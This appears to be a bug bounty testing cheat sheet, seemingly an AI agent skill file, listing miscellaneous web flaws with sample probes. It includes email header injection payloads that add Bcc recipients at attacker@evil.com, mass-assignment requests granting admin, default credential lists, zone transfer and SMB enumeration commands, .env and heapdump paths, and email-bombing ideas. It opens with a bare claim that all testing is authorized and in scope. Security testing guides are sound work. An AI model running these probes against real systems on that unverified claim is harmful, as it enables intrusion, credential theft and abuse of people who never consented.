# Miscellaneous Web Vulnerabilities — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

Techniques that don't fit cleanly into a single category but appear frequently in real bug bounty writeups.

## Email Security Issues

### SPF/DKIM/DMARC Misconfiguration
```
# Check for missing/weak email authentication
dig txt target.com | grep spf
dig txt _dmarc.target.com
dig txt selector1._domainkey.target.com

# Missing SPF → email spoofing
# DMARC p=none → no enforcement
# Overly permissive SPF (include too many services)
```

### Email Verification Bypass
- Register with unverified email, access features before verification
- Change email after verification, new email not re-verified
- Email change doesn't invalidate previous sessions
- Registration with email+alias (user+tag@gmail.com)
- Unicode normalization in email comparison

### Email Header Injection
```
# Inject additional headers in email sending features
to=victim@test.com%0aCc:attacker@evil.com
subject=test%0aBcc:attacker@evil.com
from=test%0d%0aContent-Type:text/html%0d%0a%0d%0a<html>phishing</html>
```

### Email Flooding / No Rate Limit
- Password reset with no rate limit → email bomb
- Contact form with no rate limit → spam
- Invite feature with no limit → abuse
- Newsletter subscription without double opt-in

## API Security Issues

### API Key/Token Exposure
```
# Check JavaScript bundles for hardcoded keys
grep -rn "api_key\|apiKey\|api-key\|secret\|token\|password" *.js

# Common exposed keys:
# - Google Maps API key (can be abused for billing)
# - AWS access keys
# - Stripe publishable key (sometimes secret key too)
# - Firebase config (check security rules)
# - Twilio credentials
# - SendGrid API key
```

### API Versioning Issues
```
# Old API versions may lack security controls
/api/v1/users → has IDOR
/api/v2/users → IDOR fixed
# But v1 still accessible!

# Try: /api/v0/, /api/v1/, /api/v2/, /api/v3/
# Try: /api/beta/, /api/internal/, /api/debug/
```

### Swagger/OpenAPI Exposure
```
/swagger.json
/swagger-ui.html
/api-docs
/openapi.json
/v2/api-docs
/v3/api-docs
/.well-known/openapi.json
```

### Mass Assignment / Auto-Binding
```json
// Registration endpoint
POST /api/register
{"username": "test", "password": "test123", "role": "admin", "is_verified": true}

// Profile update
PUT /api/profile
{"name": "test", "email": "test@test.com", "role": "admin", "balance": 99999}
```

## Configuration Exposure

### Debug Mode in Production
```
# Django debug mode
Access non-existent URL → full traceback with settings

# Laravel debug mode
Access error → full stack trace with environment variables

# Spring Boot Actuator
/actuator/env → environment variables
/actuator/configprops → configuration properties
/actuator/heapdump → JVM heap dump
/actuator/mappings → all URL mappings
```

### Source Code / Backup Files
```
# Backup files
/index.php.bak
/config.php.old
/config.php~
/config.php.swp
/.config.php.swp
/WEB-INF/web.xml
/.git/config
/.svn/entries
/.env
/.env.production
/.env.local
```

### Default Credentials
```
admin:admin
admin:password
root:root
test:test
demo:demo
guest:guest
# Check documentation for default credentials
# CMS-specific: WordPress wp-admin, Drupal /user/login
```

## DNS/Infrastructure Issues

### DNSSEC Misconfiguration
```
dig +dnssec target.com
# Missing DNSSEC → DNS spoofing possible
# Misconfigured DNSSEC → availability issues
```

### DNS Zone Transfer
```
dig axfr @ns1.target.com target.com
# If allowed: full subdomain enumeration
# Reveals internal hostnames, staging servers
```

### NFS/SMB Exposure
```
showmount -e target.com
smbclient -L //target.com -N
# Exposed shares may contain sensitive data
```

## Cryptographic Issues

### Weak TLS Configuration
```
# SSLv3, TLS 1.0, TLS 1.1 enabled
# Weak cipher suites (RC4, DES, 3DES, NULL)
# Missing HSTS header
# Certificate issues (expired, wrong domain, self-signed)

# Test: testssl.sh target.com
# Or: sslyze --regular target.com
```

### Weak Password Reset Tokens
```
# Sequential tokens: token=1234 → token=1235
# Timestamp-based: token=base64(timestamp+userid)
# Short tokens: 4-6 character tokens brutable
# Predictable random: weak PRNG
```

### Weak Session Tokens
```
# Short session IDs
# Predictable session IDs (sequential, timestamp-based)
# Session tokens in URL (leaks via Referer)
# No session rotation after login
# No session invalidation after password change
```

## Content/UI Issues

### Content Spoofing / Text Injection
```
# Inject text into error messages
/page?error=Your+account+has+been+hacked+call+555-1234

# Inject into email templates
# Inject into PDF generation
# Inject into SMS messages
```

### Tabnabbing (window.opener)
```html
# Links with target="_blank" without rel="noopener noreferrer"
<a href="https://evil.com" target="_blank">Click</a>
# evil.com can: window.opener.location = "https://phishing.com"
# Victim's original tab redirects to phishing page
```

### HTTP Response Headers Missing
```
# Security headers to check:
X-Content-Type-Options: nosniff        → MIME sniffing attacks
X-Frame-Options: DENY                  → clickjacking
Content-Security-Policy: ...           → XSS mitigation
Strict-Transport-Security: ...         → HTTPS enforcement
Referrer-Policy: no-referrer           → information leakage
Permissions-Policy: ...                → feature restriction
X-XSS-Protection: 0                   → (deprecated, set to 0)
```

### Cookie Security Flags
```
# Missing Secure flag → cookie sent over HTTP
# Missing HttpOnly → accessible via JavaScript (XSS)
# Missing SameSite → CSRF risk
# Overly broad Domain → shared across subdomains
# Overly broad Path → accessible from unintended paths
```

## Rate Limiting Issues

### Password Reset No Rate Limit
```
# Send 1000 password reset emails
# Used for email bombing
# Or brute-force reset tokens
```

### Registration No Rate Limit
```
# Mass account creation
# Used for spam, vote manipulation, referral abuse
```

### API Endpoint No Rate Limit
```
# Expensive operations without throttling
# Report generation, export, search
# Can lead to DoS or data scraping
```

## Miscellaneous High-Impact Patterns

### Account Enumeration
```
# Different responses for valid vs invalid users:
# - Different error messages ("Invalid password" vs "User not found")
# - Different response times (bcrypt check only for valid users)
# - Different HTTP status codes
# - Different response lengths
# - Password reset: "Email sent" vs "User not found"
# - Registration: "Email taken" vs success
```

### Improper Error Handling
```
# Stack traces revealing:
# - Internal file paths
# - Database connection strings
# - Framework versions
# - Internal IP addresses
# - API keys in environment variables
```

### Unsafe File Handling
```
# Symlink attacks in archive extraction
# SSRF via file:// in document import
# Path traversal in filename parameter
# Unrestricted file types in upload
# No antivirus scanning on uploads
# Stored XSS via filename display
```

### Integer Overflow / Underflow
```
# Negative values in quantity, amount, balance
# MAX_INT overflow → negative values
# Floating point precision errors
# Type confusion: string "0" vs integer 0
```

## References
- 1498 miscellaneous writeups catalogued from bug bounty reports
- Covers patterns from: email security, API misconfiguration, debug exposure, DNS issues, crypto weaknesses, content spoofing, rate limiting, error handling
- For specific vulnerability types, see dedicated skill files
